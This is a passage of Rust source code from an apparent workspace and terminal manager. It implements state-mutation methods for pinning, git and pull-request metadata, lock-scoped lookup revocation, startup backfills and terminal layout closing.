        host_id: Option<i64>,
    ) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let workspace = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("Workspace not found: {workspace_id}"))?;
        workspace.host_id = host_id;
        Ok(())
    }

    /// Toggle agent-completion desktop notifications for a workspace.
    /// Returns true if the workspace was found. Only gates the OS popup;
    /// status pills are driven separately and stay live.
    pub fn set_workspace_muted(&self, workspace_id: &str, muted: bool) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
        {
            workspace.notifications_muted = muted;
            return true;
        }
        false
    }

    /// Pin or unpin a workspace in the workspace inbox.
    ///
    /// Returns `Ok(true)` only when the timestamp actually changed, so raced
    /// clients and repeated clicks are idempotent and do not emit or persist a
    /// redundant full snapshot. Re-pinning preserves the original timestamp;
    /// it marks membership, not a manual sort order.
    pub fn set_workspace_pinned(
        &self,
        workspace_id: &str,
        pinned: bool,
    ) -> Result<bool, String> {
        let mut snapshot = self.inner.lock().unwrap();
        let workspace = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No workspace found for {workspace_id}"))?;

        if pinned {
            if workspace.pinned_at.is_some() {
                return Ok(false);
            }
            workspace.pinned_at = Some(current_time_ms_signed());
        } else {
            if workspace.pinned_at.is_none() {
                return Ok(false);
            }
            workspace.pinned_at = None;
        }
        Ok(true)
    }

    /// Write a workspace's `pinned_at` verbatim, for restoring a pin that
    /// already has a history.
    ///
    /// `set_workspace_pinned(id, true)` stamps *now*, which is right for a
    /// click but wrong for unarchive: the archived entry carries the moment the
    /// user originally pinned, and re-stamping would silently rewrite it. The
    /// stored index (not `pinned_at`) drives the pinned block's order, so the
    /// damage is invisible in the sidebar — which is exactly why it needs a
    /// dedicated seam rather than trust.
    ///
    /// Returns `Ok(true)` only when the value actually changed, matching
    /// `set_workspace_pinned`'s emit/persist contract.
    pub fn restore_workspace_pinned_at(
        &self,
        workspace_id: &str,
        pinned_at: Option<i64>,
    ) -> Result<bool, String> {
        let mut snapshot = self.inner.lock().unwrap();
        let workspace = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No workspace found for {workspace_id}"))?;

        if workspace.pinned_at == pinned_at {
            return Ok(false);
        }
        workspace.pinned_at = pinned_at;
        Ok(true)
    }

    /// Returns true when at least one field actually moved. The periodic
    /// sweeps use that to emit a snapshot only when a workspace's git
    /// metadata changed — re-running the same 5 s refresh over an idle
    /// fleet must not cost a full-state serialise + IPC + render pass.
    #[allow(clippy::too_many_arguments)]
    pub fn update_workspace_git_info(
        &self,
        workspace_id: &str,
        is_git: bool,
        branch: Option<String>,
        ahead: u32,
        behind: u32,
        additions: u32,
        deletions: u32,
        changed_files: u32,
    ) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        write_workspace_git(
            &mut snapshot,
            workspace_id,
            WorkspaceGitDelta {
                is_git,
                git_branch: branch,
                git_ahead: ahead,
                git_behind: behind,
                git_additions: additions,
                git_deletions: deletions,
                git_changed_files: changed_files,
            },
        )
    }

    /// The same write as [`Self::update_workspace_git_info`], but returning the
    /// delta to ship instead of a bare "changed" flag — the mutation and the
    /// revision stamp happen under one lock acquisition. Used by the periodic
    /// git sweep, whose steady state is "one workspace's branch counters
    /// moved" and which has no business re-shipping the whole app state.
    pub fn update_workspace_git_info_delta(
        &self,
        workspace_id: &str,
        git: WorkspaceGitDelta,
    ) -> Option<RevisionedDelta> {
        self.mutate_with_delta(|snapshot| {
            write_workspace_git(snapshot, workspace_id, git.clone()).then(|| {
                AppStateDelta::WorkspaceGit {
                    workspace_id: workspace_id.to_string(),
                    git,
                }
            })
        })
    }

    /// Capture all background lookup authorities before any detection/auth or
    /// batch I/O. Capturing later (after A returns while B is pending) would
    /// accidentally authorize an old answer with a newer refresh generation.
    pub(crate) fn workspace_pr_poll_lookups(&self) -> Vec<WorkspacePrLookup> {
        let snapshot = self.inner.lock().unwrap();
        let mut authorities = self.pr_lookup_authorities.lock().unwrap();
        authorities.retain(|id, _| snapshot.workspaces.iter().any(|w| w.workspace_id.0 == *id));
        snapshot
            .workspaces
            .iter()
            .filter(|w| !w.attach_only)
            .map(|w| {
                let authority = authorities
                    .entry(w.workspace_id.0.clone())
                    .or_insert_with(|| Arc::new(()))
                    .clone();
                WorkspacePrLookup {
                    workspace_id: w.workspace_id.0.clone(),
                    cwd: w.worktree_path.clone().unwrap_or_else(|| w.cwd.clone()),
                    authority,
                    explicit: false,
                }
            })
            .collect()
    }

    /// Capture the command path and matched stored project roots while revoking
    /// pre-mutation reads under the same state lock. Retain this scope across
    /// I/O; completion must not depend on the initiating workspace staying live.
    pub(crate) fn invalidate_workspace_pr_lookups_for_path(
        &self,
        path: &str,
    ) -> WorkspacePrMutationScope {
        let snapshot = self.inner.lock().unwrap();
        let mut scope = WorkspacePrMutationScope {
            paths: vec![path.to_owned()],
        };
        let roots: Vec<String> = snapshot
            .workspaces
            .iter()
            .filter(|w| scope.matches(w))
            .filter_map(|w| w.project_root.clone())
            .collect();
        scope.paths.extend(roots);
        let mut authorities = self.pr_lookup_authorities.lock().unwrap();
        for workspace in snapshot.workspaces.iter().filter(|w| scope.matches(w)) {
            authorities.remove(&workspace.workspace_id.0);
        }
        scope
    }

    /// Revoke during-mutation reads for matching CURRENT workspaces, including
    /// siblings created after the initial revocation, using only retained paths.
    pub(crate) fn invalidate_workspace_pr_lookups_for_scope(
        &self,
        scope: &WorkspacePrMutationScope,
    ) {
        let snapshot = self.inner.lock().unwrap();
        let mut authorities = self.pr_lookup_authorities.lock().unwrap();
        for workspace in snapshot.workspaces.iter().filter(|w| scope.matches(w)) {
            authorities.remove(&workspace.workspace_id.0);
        }
    }

    /// An explicit refresh supersedes older reads immediately, even if its
    /// lookup later preserves the pill or writes identical data.
    pub(crate) fn begin_workspace_pr_refresh(
        &self,
        workspace_id: &str,
    ) -> Result<WorkspacePrLookup, String> {
        let snapshot = self.inner.lock().unwrap();
        let workspace = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id.0 == workspace_id && !w.attach_only)
            .ok_or_else(|| format!("No local workspace found: {workspace_id}"))?;
        let authority = Arc::new(());
        self.pr_lookup_authorities
            .lock()
            .unwrap()
            .insert(workspace_id.to_owned(), authority.clone());
        Ok(WorkspacePrLookup {
            workspace_id: workspace_id.to_owned(),
            cwd: workspace
                .worktree_path
                .clone()
                .unwrap_or_else(|| workspace.cwd.clone()),
            authority,
            explicit: true,
        })
    }

    /// Validate id, current local checkout and generation, then publish both
    /// the PR list and its scalars under the same state lock. Rejected and
    /// unchanged publications keep the poller's emit gate closed.
    pub(crate) fn publish_workspace_pr_lookup(
        &self,
        lookup: &WorkspacePrLookup,
        outcome: crate::github::WorkspacePrsOutcome,
    ) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let Some(workspace) = snapshot.workspaces.iter_mut().find(|w| {
            w.workspace_id.0 == lookup.workspace_id
                && !w.attach_only
                && w.worktree_path.as_deref().unwrap_or(&w.cwd) == lookup.cwd
        }) else {
            return false;
        };
        let mut authorities = self.pr_lookup_authorities.lock().unwrap();
        if !authorities
            .get(&lookup.workspace_id)
            .is_some_and(|current| Arc::ptr_eq(current, &lookup.authority))
        {
            return false;
        }
        // Fence background reads captured DURING an explicit refresh as well.
        // Only its still-current completion may advance authority; a stale
        // no-op/Preserve completion must never reauthorize an older batch.
        if lookup.explicit {
            authorities.insert(lookup.workspace_id.clone(), Arc::new(()));
        }
        match outcome {
            crate::github::WorkspacePrsOutcome::Write(prs) => {
                write_workspace_prs(workspace, crate::workspace_pr_rows(prs))
            }
            crate::github::WorkspacePrsOutcome::Clear => write_workspace_prs(workspace, Vec::new()),
            crate::github::WorkspacePrsOutcome::Preserve => false,
        }
    }

    /// Returns true when the stored PR pill actually changed (same
    /// emit-gating contract as `update_workspace_git_info`).
    pub fn update_workspace_pr_info(
        &self,
        workspace_id: &str,
        pr_number: Option<u32>,
        pr_state: Option<String>,
        pr_url: Option<String>,
        pr_head_branch: Option<String>,
    ) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
        else {
            return false;
        };
        // Immediate writes revoke older lookups even when the value is equal.
        self.pr_lookup_authorities
            .lock()
            .unwrap()
            .remove(workspace_id);
        // The head branch joins the equality gate rather than riding along
        // silently: a badge that stays numerically identical while moving
        // from the current branch to a side branch (or back) changes whether
        // auto-settle may act on it, and an ungated write would leave that
        // switch unemitted.
        if workspace.pr_number == pr_number
            && workspace.pr_state == pr_state
            && workspace.pr_url == pr_url
            && workspace.pr_head_branch == pr_head_branch
        {
            return false;
        }
        workspace.pr_number = pr_number;
        workspace.pr_state = pr_state;
        workspace.pr_url = pr_url;
        workspace.pr_head_branch = pr_head_branch;
        true
    }

    /// Replace the whole set of PRs a workspace owns, deriving the flat
    /// `pr_*` scalars from its head.
    ///
    /// Immediate writes revoke pending lookups, including no-op writes. The
    /// async pollers use `publish_workspace_pr_lookup` instead. This exists alongside
    /// `update_workspace_pr_info` rather than replacing it because the
    /// worktree-creation seed knows a PR *number* and nothing else, which is
    /// not enough to build a `WorkspacePr`; that path stays scalar-only and is
    /// overwritten by the first poll. Keeping one writer per shape means the
    /// list and the scalars can never disagree about the primary.
    ///
    /// Same emit-gating contract as the other updaters — returns true only
    /// when something actually moved.
    pub fn update_workspace_prs(&self, workspace_id: &str, prs: Vec<WorkspacePr>) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
        else {
            return false;
        };
        self.pr_lookup_authorities
            .lock()
            .unwrap()
            .remove(workspace_id);
        write_workspace_prs(workspace, prs)
    }

    /// Record the branch a worktree workspace was created from. Set once at
    /// create time; callers emit app state themselves.
    /// Record which workspace started this one (a started suggested task).
    pub fn set_workspace_parent(&self, workspace_id: &str, parent_workspace_id: Option<String>) {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
        {
            workspace.parent_workspace_id = parent_workspace_id;
        }
    }

    pub fn set_workspace_base_branch(&self, workspace_id: &str, base_branch: Option<String>) {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
        {
            workspace.base_branch = base_branch;
        }
    }

    /// Stamp the detected hosting product on a workspace. Kept separate
    /// from `update_workspace_pr_info` rather than folded into its
    /// argument list because the two answer different questions: the
    /// provider is known even when the PR lookup fails or is skipped
    /// entirely, so it must be writable on ticks where the pill is
    /// deliberately preserved. Same emit-gating contract — returns true
    /// only when the stored value actually moved.
    pub fn update_workspace_provider_kind(
        &self,
        workspace_id: &str,
        provider_kind: Option<String>,
    ) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
        else {
            return false;
        };
        if workspace.provider_kind == provider_kind {
            return false;
        }
        workspace.provider_kind = provider_kind;
        true
    }

    pub fn set_workspace_worktree(
        &self,
        workspace_id: &str,
        worktree_path: String,
        title: String,
    ) {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
        {
            if workspace.worktree_path.as_ref() != Some(&worktree_path) {
                self.pr_lookup_authorities
                    .lock()
                    .unwrap()
                    .remove(workspace_id);
            }
            workspace.worktree_path = Some(worktree_path);
            workspace.title = title;
        }
    }

    /// Returns true when the stored issue card actually changed (same
    /// emit-gating contract as `update_workspace_git_info`).
    pub fn link_workspace_issue(
        &self,
        workspace_id: &str,
        linked_issue: crate::github::LinkedIssue,
    ) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
        else {
            return false;
        };
        // `LinkedIssue` has no `PartialEq` (it crosses serde boundaries in
        // github.rs), so compare the display fields the sidebar renders.
        if let Some(current) = &workspace.linked_issue {
            if current.number == linked_issue.number
                && current.title == linked_issue.title
                && current.state == linked_issue.state
                && current.labels == linked_issue.labels
            {
                return false;
            }
        }
        workspace.linked_issue = Some(linked_issue);
        true
    }

    pub fn unlink_workspace_issue(&self, workspace_id: &str) {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
        {
            workspace.linked_issue = None;
        }
    }

    pub fn set_workspace_project_root(&self, workspace_id: &str, project_root: String) {
        // Read the on-disk checkout path + branch under a brief lock so
        // the git subprocesses below (uid + protection) run WITHOUT
        // holding the state mutex. The checkout to classify is the
        // worktree dir when this is a worktree, else the project root.
        let (checkout_path, git_branch) = {
            let snapshot = self.inner.lock().unwrap();
            match snapshot
                .workspaces
                .iter()
                .find(|w| w.workspace_id.0 == workspace_id)
            {
                Some(w) => (
                    w.worktree_path
                        .clone()
                        .unwrap_or_else(|| project_root.clone()),
                    w.git_branch.clone(),
                ),
                None => return,
            }
        };

        // Compute the deterministic project_uid OUTSIDE the lock — the
        // git remote lookup spawns a subprocess and we don't want to
        // hold the state mutex across it. Uses the canonical remote when
        // the repo has one (so it converges with the same repo on other
        // devices/hosts), else the project-root path. Matches the daemon
        // (`remote::workspace::create`) so a host copy and a local copy
        // of the same repo share a project_uid.
        let remote =
            crate::project_identity::git_canonical_remote(std::path::Path::new(&project_root));
        let project_uid =
            crate::project_identity::project_uid_for(remote.as_deref(), &project_root);

        // Repo-root protection (also outside the lock — more git
        // subprocesses). Divergence-safe: a full copy under the
        // worktrees tree is NOT protected even though its `.git` is a
        // directory (see `crate::git::is_protected_repo_root`).
        let protected = crate::git::is_protected_repo_root(
            std::path::Path::new(&checkout_path),
            git_branch.as_deref(),
        );
        // Cheap pure-filesystem check (no subprocess): is this checkout a
        // divergent full copy living in the worktrees tree?
        let divergent_copy =
            crate::git::is_divergent_copy(std::path::Path::new(&checkout_path));

        let mut snapshot = self.inner.lock().unwrap();
        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
        {
            // kind: a worktree has worktree_path set (the per-branch
            // checkout); otherwise this is the repo root (main).
            let kind = if workspace.worktree_path.is_some() {
                "worktree"
            } else {
                "main"
            };
            workspace.project_root = Some(project_root);
            workspace.project_uid = Some(project_uid);
            workspace.workspace_kind = Some(kind.to_string());
            workspace.protected = protected;
            workspace.divergent_copy = divergent_copy;
        }
    }

    /// Boot backfill for `protected` on workspaces that predate the
    /// repo-unit-sync change (new workspaces get it stamped at create
    /// time in `set_workspace_project_root`). Spawns git subprocesses
    /// per workspace, so callers MUST run this off the app-startup path
    /// (a background thread). Skips remote (host-backed) workspaces —
    /// their files may not exist locally and they're never protected on
    /// this device.
    ///
    /// Also chains [`Self::backfill_workspace_activity`] — see the note
    /// at the call site for why the two share one background pass.
    pub fn backfill_workspace_protection(&self) {
        // Snapshot the inputs (id, checkout path, branch) under a brief
        // lock so the git work below runs unlocked.
        let inputs: Vec<(String, String, Option<String>)> = {
            let snapshot = self.inner.lock().unwrap();
            snapshot
                .workspaces
                .iter()
                .filter(|w| w.host_id.is_none())
                .map(|w| {
                    let checkout = w
                        .worktree_path
                        .clone()
                        .or_else(|| w.project_root.clone())
                        .unwrap_or_else(|| w.cwd.clone());
                    (w.workspace_id.0.clone(), checkout, w.git_branch.clone())
                })
                .collect()
        };

        let computed: Vec<(String, bool, bool)> = inputs
            .into_iter()
            .map(|(id, checkout, branch)| {
                let path = std::path::Path::new(&checkout);
                let protected =
                    crate::git::is_protected_repo_root(path, branch.as_deref());
                let divergent_copy = crate::git::is_divergent_copy(path);
                (id, protected, divergent_copy)
            })
            .collect();

        let mut snapshot = self.inner.lock().unwrap();
        for (id, protected, divergent_copy) in computed {
            if let Some(w) = snapshot
                .workspaces
                .iter_mut()
                .find(|w| w.workspace_id.0 == id)
            {
                w.protected = protected;
                w.divergent_copy = divergent_copy;
            }
        }
        drop(snapshot);

        // Ride along on this same off-boot pass rather than claiming a
        // second startup thread: both backfills walk every workspace's
        // checkout with git subprocesses and then take the state lock, so
        // running them back to back costs one thread and one lock
        // hand-off instead of two threads contending during startup.
        self.backfill_workspace_activity();
    }

    /// Boot backfill for `last_active_at` on workspaces persisted before
    /// that field existed. Without it every pre-existing workspace would
    /// read as "unknown" forever and the idle sweep would never act on
    /// the history that is actually sitting on disk.
    ///
    /// Shells out to git per workspace, so it inherits
    /// `backfill_workspace_protection`'s rule: never on the app-startup
    /// path. Cost is bounded — only workspaces still missing the stamp
    /// are probed, so this is a one-time pass that goes empty on the
    /// next launch.
    ///
    /// Skips host-backed and attach-only workspaces: their paths name
    /// directories on another machine, so probing them locally would
    /// either miss or, worse, date an unrelated same-named directory on
    /// this device.
    ///
    /// That skip is why adopted workspaces
    /// ([`Self::create_synced_workspace_shell`] /
    /// [`Self::create_synced_root_shell`]) are dated a launch late rather
    /// than never: the shell carries `host_id` only until its pull lands,
    /// and adoption clears it as soon as the files are local, so the next
    /// boot pass sees an ordinary local checkout with no stamp and reads
    /// its real date out of the git history that came across with it.
    /// Until then it stays `None`, which the frontend treats as unknown
    /// and refuses to sweep on — the honest state for a workspace whose
    /// files have not arrived yet.
    pub fn backfill_workspace_activity(&self) {
        let inputs: Vec<(String, String)> = {
            let snapshot = self.inner.lock().unwrap();
            snapshot
                .workspaces
                .iter()
                .filter(|w| w.last_active_at.is_none() && w.host_id.is_none() && !w.attach_only)
                .map(|w| {
                    let checkout = w
                        .worktree_path
                        .clone()
                        .or_else(|| w.project_root.clone())
                        .unwrap_or_else(|| w.cwd.clone());
                    (w.workspace_id.0.clone(), checkout)
                })
                .collect()
        };
        if inputs.is_empty() {
            return;
        }

        let computed: Vec<(String, i64)> = inputs
            .into_iter()
            .filter_map(|(id, checkout)| {
                derive_last_activity_ms(Path::new(&checkout)).map(|ms| (id, ms))
            })
            .collect();

        let mut snapshot = self.inner.lock().unwrap();
        for (id, derived) in computed {
            if let Some(w) = snapshot
                .workspaces
                .iter_mut()
                .find(|w| w.workspace_id.0 == id)
            {
                // The lock was released for the git work above, so an
                // agent may have stamped a real, newer timestamp in the
                // meantime — a derived guess must never overwrite it.
                if w.last_active_at.is_none() {
                    w.last_active_at = Some(derived);
                }
            }
        }
    }

    /// Stamp a workspace's cross-device project identity directly from
    /// known values (e.g. the synced row the workspace was adopted
    /// from), WITHOUT recomputing the uid or touching `project_root`.
    ///
    /// Adoption uses this instead of `set_workspace_project_root`: the
    /// synced row already carries the daemon-computed `project_uid`, so
    /// copying it verbatim guarantees the adopted workspace converges
    /// with its siblings on every device — including local-only repos,
    /// whose path-derived uid would otherwise DIVERGE if recomputed
    /// against the (different) local landing path. Without this stamp
    /// the shell's `project_uid: None` also gets pushed back to the
    /// sync row by `reconcile_from_snapshot` (a plain SET, not COALESCE),
    /// actively wiping the row's identity.
    pub fn set_workspace_project_identity(
        &self,
        workspace_id: &str,
        project_uid: Option<String>,
        workspace_kind: Option<String>,
    ) {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
        {
            if project_uid.is_some() {
                workspace.project_uid = project_uid;
            }
            if workspace_kind.is_some() {
                workspace.workspace_kind = workspace_kind;
            }
        }
    }

    pub fn set_workspace_type(&self, workspace_id: &str, workspace_type: WorkspaceType) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
        {
            workspace.workspace_type = workspace_type;
            true
        } else {
            false
        }
    }

    /// First workspace with `workspace_type == Home`, if any.
    pub fn find_home_workspace_id(&self) -> Option<String> {
        let snapshot = self.inner.lock().unwrap();
        snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_type == WorkspaceType::Home)
            .map(|w| w.workspace_id.0.clone())
    }

    /// Replace the detected-port list, change-gated. The whole domain is one
    /// array, so the delta carries it wholesale.
    pub fn update_detected_ports_delta(
        &self,
        ports: Vec<PortInfoSnapshot>,
    ) -> Option<RevisionedDelta> {
        self.mutate_with_delta(|snapshot| {
            if snapshot.detected_ports == ports {
                return None;
            }
            snapshot.detected_ports = ports.clone();
            Some(AppStateDelta::DetectedPorts { ports })
        })
    }

    /// Returns workspace_id -> cwd for all workspaces.
    pub fn all_workspace_cwds(&self) -> std::collections::HashMap<String, String> {
        let snapshot = self.inner.lock().unwrap();
        snapshot
            .workspaces
            .iter()
            // Attach-in-place ("open on host") workspaces have no local
            // checkout — their `cwd` is a host path that doesn't exist on
            // this device, so the periodic git enrichment sweep must skip
            // them (it would spawn 5-8 doomed git subprocesses every tick).
            .filter(|w| !w.attach_only)
            .map(|w| (w.workspace_id.0.clone(), w.cwd.clone()))
            .collect()
    }

    /// `(cwd, project_root)` for every workspace with a local checkout — the
    /// exact input [`crate::jobs::dedupe_fetch_targets`] needs. Narrow on
    /// purpose: the fetch sweep used to deep-clone the whole app state once a
    /// minute to read two strings per workspace. Attach-in-place workspaces are
    /// filtered for the same reason [`Self::all_workspace_cwds`] filters them.
    pub fn fetchable_workspace_checkouts(&self) -> Vec<(String, Option<String>)> {
        let snapshot = self.inner.lock().unwrap();
        snapshot
            .workspaces
            .iter()
            .filter(|w| !w.attach_only)
            .map(|w| (w.cwd.clone(), w.project_root.clone()))
            .collect()
    }

    /// `(workspace_id, checkout_path)` inputs for the provider PR poller.
    /// Attach-in-place paths live on another machine and are not valid local
    /// subprocess working directories.
    pub fn workspace_provider_poll_targets(&self) -> Vec<(String, String)> {
        let snapshot = self.inner.lock().unwrap();
        snapshot
            .workspaces
            .iter()
            .filter(|workspace| !workspace.attach_only)
            .map(|workspace| {
                (
                    workspace.workspace_id.0.clone(),
                    workspace
                        .worktree_path
                        .clone()
                        .unwrap_or_else(|| workspace.cwd.clone()),
                )
            })
            .collect()
    }

    /// The status of the pane running `session_id`, or `None` when the session
    /// has no pane or the pane is idle. Narrow on purpose: the agent-exit
    /// monitor polls this once a second per monitored session, and cloning the
    /// whole app state to read one enum was the entire cost of that tick.
    pub fn pane_status_for_session(&self, session_id: &str) -> Option<PaneStatus> {
        let snapshot = self.inner.lock().unwrap();
        let pane_id = snapshot.workspaces.iter().find_map(|ws| {
            ws.surfaces
                .iter()
                .find_map(|s| find_terminal_pane_id(&s.root, session_id))
        })?;
        snapshot.pane_statuses.get(&pane_id.0).cloned()
    }

    /// Returns absolute path -> workspace_id for all workspaces, covering
    /// both the working directory and the git worktree path. The inverse
    /// direction of `all_workspace_cwds` (path is the key) because Docker
    /// container matching looks up by the compose `working_dir` path. Paths
    /// are stored with any trailing slash trimmed so lookups normalize.
    ///
    /// A chat child workspace only borrows its parent's folder, so the
    /// workspace that owns a folder keeps it; children get a folder only
    /// when no owner is open, and then the earliest child does.
    pub fn all_workspace_paths(&self) -> std::collections::HashMap<String, String> {
        let snapshot = self.inner.lock().unwrap();
        let mut map = std::collections::HashMap::new();
        let mut borrowed = std::collections::HashMap::new();
        for w in &snapshot.workspaces {
            let id = w.workspace_id.0.clone();
            let paths = std::iter::once(w.cwd.as_str())
                .chain(w.worktree_path.as_deref())
                .map(|path| path.trim_end_matches('/'))
                .filter(|path| !path.is_empty());
            for path in paths {
                if w.is_chat_child() {
                    borrowed.entry(path.to_string()).or_insert_with(|| id.clone());
                } else {
                    map.insert(path.to_string(), id.clone());
                }
            }
        }
        for (path, id) in borrowed {
            map.entry(path).or_insert(id);
        }
        map
    }

    /// Returns session_id -> workspace_id for all terminal sessions across all workspaces.
    pub fn all_session_workspaces(&self) -> std::collections::HashMap<String, String> {
        let snapshot = self.inner.lock().unwrap();
        let mut map = std::collections::HashMap::new();
        for workspace in &snapshot.workspaces {
            for session_id in collect_terminal_sessions(&workspace.surfaces) {
                map.insert(session_id, workspace.workspace_id.0.clone());
            }
        }
        map
    }

    #[cfg(unix)]
    pub(crate) fn terminal_session_owners(
        &self,
        replacements: &[crate::database::daemon_closes::PendingTerminalReplacement],
    ) -> HashSet<(String, String)> {
        let snapshot = self.inner.lock().unwrap();
        let mut owners: HashSet<_> = snapshot.workspaces.iter().flat_map(|workspace| {
            collect_terminal_sessions(&workspace.surfaces).into_iter()
                .map(|session_id| (workspace.workspace_id.0.clone(), session_id))
        }).collect();
        owners.extend(retained_layouts().terminal_owners(replacements));
        owners
    }

    #[cfg(unix)]
    pub(crate) fn orphaned_daemon_shells(
        &self,
        shells: Vec<crate::database::daemon_closes::PendingDaemonClose>,
        replacements: &[crate::database::daemon_closes::PendingTerminalReplacement],
    ) -> Vec<crate::database::daemon_closes::PendingDaemonClose> {
        let owners = self.terminal_session_owners(replacements);
        shells.into_iter().filter(|shell|
            !owners.contains(&(shell.route.workspace_id.clone(), shell.session_id.clone()))
        ).collect()
    }

    pub fn active_workspace_cwd(&self) -> Option<(String, String)> {
        let snapshot = self.inner.lock().unwrap();
        let workspace = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == snapshot.active_workspace_id)?;
        // Attach-in-place workspaces have no local checkout, so the active-
        // workspace PR/issue refresh (which shells out to `gh` in `cwd`)
        // would run against a path that doesn't exist on this device.
        if workspace.attach_only {
            return None;
        }
        Some((workspace.workspace_id.0.clone(), workspace.cwd.clone()))
    }

    pub fn update_workspace_cwd(&self, workspace_id: &str, cwd: String) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
        {
            if workspace.cwd != cwd {
                self.pr_lookup_authorities
                    .lock()
                    .unwrap()
                    .remove(workspace_id);
            }
            workspace.cwd = cwd;
            return true;
        }
        false
    }

    /// Read the original close scope and lease its terminal membership until
    /// the caller finishes journaling and publishes the removal.
    pub(crate) fn prepare_terminal_layout_close<T>(
        &self,
        intent: &LayoutCloseIntent,
        prepare: impl FnOnce(&str, &[SessionId]) -> T,
    ) -> Result<(TerminalCloseScope<'_>, T), String> {
        let snapshot = self.inner.lock().unwrap();
        let workspace = |id: &str| snapshot.workspaces.iter().find(|workspace| workspace.workspace_id.0 == id)
            .ok_or_else(|| format!("No workspace found for {id}"));
        let (workspace, sessions, scope) = match intent {
            LayoutCloseIntent::ConsumedArchive { .. } => return Err("Archive consumption is a replay-only close".into()),
            LayoutCloseIntent::Workspace(id) => {
                let workspace = workspace(id)?;
                let sessions = collect_terminal_sessions(&workspace.surfaces).into_iter().map(SessionId).collect();
                (workspace, sessions, Some(None))
            }
            LayoutCloseIntent::Archive(archive) => {
                let workspace = workspace(&archive.entry.workspace_id)?;
                let sessions = collect_terminal_sessions(&workspace.surfaces).into_iter().map(SessionId).collect();
                (workspace, sessions, Some(None))
            }
            LayoutCloseIntent::Tab { workspace_id, tab_id } => {
                let workspace = workspace(workspace_id)?;
                let tab = workspace.tabs.iter().find(|tab| tab.tab_id == *tab_id)
                    .ok_or_else(|| format!("No tab found for {tab_id}"))?;
                let mut sessions = Vec::new();
                if let Some(surface_id) = &tab.surface_id {
                    if let Some(surface) = workspace.surfaces.iter().find(|surface| surface.surface_id == *surface_id) {
                        collect_session_ids_from_tree(&surface.root, &mut sessions);
                    }
                }
                (workspace, sessions, tab.surface_id.clone().map(Some))
            }
            LayoutCloseIntent::Pane(id) => {
                let (workspace, surface) = find_pane_location(&snapshot.workspaces, id)
                    .ok_or_else(|| format!("No pane found for {id}"))?;
                let workspace = &snapshot.workspaces[workspace];
                let root = &workspace.surfaces[surface].root;
                if let Some(remaining) = remove_pane_from_tree(root, id) {
                    first_leaf_pane_id(&remaining).ok_or("No fallback pane available after close")?;
                }
                let sessions = session_id_for_pane(root, &PaneId(id.clone())).into_iter().collect();
                (workspace, sessions, None)
            }
            LayoutCloseIntent::Session { workspace_id: _, session_id } => {
                if snapshot.terminal_sessions.len() <= 1 {
                    return Err("Cannot close the last terminal session".into());
                }
                let session = snapshot.terminal_sessions.iter().find(|session| session.session_id.0 == *session_id)
                    .ok_or_else(|| format!("No terminal session found for {session_id}"))?;
                let (workspace, surface) = snapshot.workspaces.iter().find_map(|workspace| {
                    workspace.surfaces.iter().find(|surface| pane_tree_contains_session(&surface.root, session_id))
                        .map(|surface| (workspace, surface))
                }).ok_or_else(|| format!("No fallback session available after closing {session_id}"))?;
                let root = remove_terminal_from_tree(&surface.root, session_id)
                    .ok_or_else(|| format!("Unable to remove session {session_id} from pane tree"))?;
                first_terminal_pane(&root).ok_or("Pane tree lost its last terminal pane unexpectedly")?;
                (workspace, vec![session.session_id.clone()], None)
            }
        };
        *self.terminal_close_scope.lock().unwrap() = scope.map(|surface| (workspace.workspace_id.clone(), surface));
        let lease = TerminalCloseScope(&self.terminal_close_scope);
        Ok((lease, prepare(&workspace.workspace_id.0, &sessions)))
    }

    fn check_terminal_creation(&self, workspace: &WorkspaceId, surface: Option<&SurfaceId>) -> Result<(), String> {
        if self.terminal_close_scope.lock().unwrap().as_ref().is_some_and(|(closing, target)| {
            closing == workspace && (target.is_none() || target.as_ref() == surface)
        }) {
            return Err("Cannot create a terminal while its workspace or tab is closing".into());
        }
